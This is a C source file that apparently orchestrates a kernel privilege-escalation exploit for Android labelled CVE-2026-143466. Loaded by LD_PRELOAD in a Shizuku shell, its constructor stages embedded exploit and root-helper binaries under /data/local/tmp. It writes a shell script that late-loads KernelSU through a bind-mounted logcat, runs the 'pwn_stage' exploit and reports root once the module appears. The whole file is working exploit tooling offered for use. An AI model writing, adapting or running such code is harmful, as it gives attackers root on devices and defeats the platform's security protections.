/*
 * CVE-2026-143466 app payload supervisor.
 *
 * The app loads this with LD_PRELOAD in the Shizuku shell.  The constructor
 * stages the ARM64 engine and root helper under /data/local/tmp/uar466,
 * writes the late-load action script for CVE143466_KSU_PACKAGE, runs the
 * engine in its own process with the safe PFN-verified path enabled, then
 * waits for the KernelSU module and prints the markers the app reads.
 */
#define _GNU_SOURCE
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define WORK_DIR "/data/local/tmp/uar466"
#define PWN_PATH WORK_DIR "/pwn_stage"
#define ROOT_PATH WORK_DIR "/root_payload"
#define ACTION_PATH WORK_DIR "/umh_action.sh"
#define ACTION_LOG WORK_DIR "/umh-action.log"
#define DMESG_LOG WORK_DIR "/dmesg_after_load.log"
#define LOADER_LOG WORK_DIR "/loader.log"
#define KSUD_PATH "/data/local/tmp/ksud-s25u-kdp"
#define ROOTED_FLAG "/data/local/tmp/ROOTED_FLAG"
#define DEFAULT_MANAGER "me.weishu.kernelsu"
#define WAIT_SECONDS 600

#ifndef UAR_TARGET_LABEL
#define UAR_TARGET_LABEL "unknown"
#endif

extern const unsigned char cve143466_pwn_start[];
extern const unsigned char cve143466_pwn_end[];
extern const unsigned char cve143466_root_start[];
extern const unsigned char cve143466_root_end[];

static void say(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int write_full(int fd, const void *buf, size_t len)
{
    const unsigned char *p = buf;

    while (len) {
        ssize_t n = write(fd, p, len);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static int stage_blob(const char *path, const unsigned char *start,
                      const unsigned char *end, mode_t mode)
{
    size_t len = (size_t)(end - start);
    int fd;

    (void)unlink(path);
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) {
        say("[rmg] cannot create %s: %s\n", path, strerror(errno));
        return -1;
    }
    if (write_full(fd, start, len)) {
        say("[rmg] cannot write %s: %s\n", path, strerror(errno));
        close(fd);
        return -1;
    }
    if (fchmod(fd, mode))
        say("[rmg] chmod %s: %s\n", path, strerror(errno));
    close(fd);
    say("[rmg] staged %s (%zu bytes)\n", path, len);
    return 0;
}

static const char *manager_package(void)
{
    const char *pkg = getenv("CVE143466_KSU_PACKAGE");
    const char *c;

    if (!pkg || !*pkg)
        return DEFAULT_MANAGER;
    for (c = pkg; *c; c++)
        if (!isalnum((unsigned char)*c) && *c != '.' && *c != '_')
            return DEFAULT_MANAGER;
    return pkg;
}

static int write_action(const char *pkg)
{
    char script[4096];
    int fd;
    int n = snprintf(
        script, sizeof(script),
        "#!/system/bin/sh\n"
        "exec >%s 2>&1\n"
        "echo \"start uid=$(id -u) ctx=$(cat /proc/self/attr/current "
        "2>/dev/null) enforce=$(getenforce 2>/dev/null)\"\n"
        "echo \"logcat=$(/system/bin/logcat --version 2>&1 | head -n 1)\"\n"
        "if /system/bin/logcat --version 2>/dev/null | grep -qiE "
        "'ksud|kernelsu'; then\n"
        "  /system/bin/logcat late-load --allow-shell --package-name %s\n"
        "  rc=$?\n"
        "else\n"
        "  echo 'bind mount is not active'\n"
        "  rc=12\n"
        "fi\n"
        "echo \"late_rc=$rc\"\n"
        "grep -i kernelsu /proc/modules 2>/dev/null || echo no-module\n"
        "dmesg | tail -n 4000 > %s 2>&1\n",
        ACTION_LOG, pkg, DMESG_LOG);

    if (n < 0 || (size_t)n >= sizeof(script)) {
        say("[rmg] action script too long\n");
        return -1;
    }
    (void)unlink(ACTION_PATH);
    fd = open(ACTION_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0) {
        say("[rmg] cannot create %s: %s\n", ACTION_PATH, strerror(errno));
        return -1;
    }
    if (write_full(fd, script, (size_t)n)) {
        say("[rmg] cannot write %s: %s\n", ACTION_PATH, strerror(errno));
        close(fd);
        return -1;
    }
    (void)fchmod(fd, 0755);
    close(fd);
    say("[rmg] staged %s (manager=%s)\n", ACTION_PATH, pkg);
    return 0;
}

static int module_live(void)
{
    char line[512];
    FILE *f = fopen("/proc/modules", "r");

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "kernelsu ", 9) == 0) {
            fclose(f);
            return 1;
        }
    }
    fclose(f);
    return 0;
}

static int prepare_work_dir(void)
{
    struct stat st;

    if (stat(WORK_DIR, &st) == 0) {
        if (!S_ISDIR(st.st_mode)) {
            say("[rmg] %s is not a directory\n", WORK_DIR);
            return -1;
        }
        return 0;
    }
    if (mkdir(WORK_DIR, 0755) && errno != EEXIST) {
        say("[rmg] cannot create %s: %s\n", WORK_DIR, strerror(errno));
        return -1;
    }
    return 0;
}

static int run_supervisor(void)
{
    const char *pkg = manager_package();
    pid_t pid;
    int seconds;
    int child_done = 0;

    say("[rmg] CVE-2026-143466 UAR payload (%s)\n", UAR_TARGET_LABEL);
    if (module_live()) {
        say("[rmg] KernelSU is already live; reboot before running this "
            "payload\n");
        return 1;
    }
    if (prepare_work_dir())
        return 1;

    (void)unlink(ACTION_LOG);
    (void)unlink(DMESG_LOG);
    (void)unlink(LOADER_LOG);
    (void)unlink(ROOTED_FLAG);

    if (access(KSUD_PATH, X_OK) != 0) {
        say("[rmg] KSud is not staged at %s: %s\n", KSUD_PATH,
            strerror(errno));
        return 1;
    }
    if (stage_blob(PWN_PATH, cve143466_pwn_start, cve143466_pwn_end, 0755) ||
        stage_blob(ROOT_PATH, cve143466_root_start, cve143466_root_end, 0755) ||
        write_action(pkg))
        return 1;

    pid = fork();
    if (pid < 0) {
        say("[rmg] fork: %s\n", strerror(errno));
        return 1;
    }
    if (pid == 0) {
        if (chdir(WORK_DIR) != 0)
            say("[rmg] chdir %s: %s\n", WORK_DIR, strerror(errno));
        setenv("UAR466_SAFE_WAIT_MAP", "1", 1);
        setenv("UAR466_PAYLOAD_PATH", ROOT_PATH, 1);
        setenv("UAR466_EXIT_OK", "1", 1);
        execl(PWN_PATH, PWN_PATH, (char *)NULL);
        say("[rmg] exec %s: %s\n", PWN_PATH, strerror(errno));
        _exit(127);
    }

    say("[rmg] pwn_stage pid=%d; waiting for the module\n", (int)pid);
    for (seconds = 0; seconds < WAIT_SECONDS; seconds++) {
        if (module_live()) {
            say("[rmg] kernelsu module live\n");
            say("CVE143466_APP_ROOT_PROOF module=kernelsu child=%d\n",
                (int)pid);
            say("done=1 root=1\nexploit completed\n");
            return 0;
        }
        if (!child_done) {
            int status = 0;
            pid_t waited = waitpid(pid, &status, WNOHANG);
            if (waited == pid) {
                child_done = 1;
                if (!(WIFEXITED(status) && WEXITSTATUS(status) == 0)) {
                    say("[rmg] pwn_stage exited before the module loaded "
                        "(status=0x%x); reboot before retry\n", status);
                    say("CVE143466_APP_FAIL pwn_stage status=0x%x\n", status);
                    return 1;
                }
                say("[rmg] pwn_stage finished; waiting for the module\n");
            }
        }
        if (seconds && seconds % 10 == 0)
            say("[rmg] waiting for the module (%ds)\n", seconds);
        sleep(1);
    }

    say("[rmg] CVE143466_APP_FAIL module did not load within %ds; see %s "
        "and reboot before retry\n", WAIT_SECONDS, ACTION_LOG);
    return 1;
}

__attribute__((constructor)) static void cve143466_payload(void)
{
    static int started;

    if (started)
        return;
    started = 1;
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    if (run_supervisor() != 0)
        _exit(1);
}
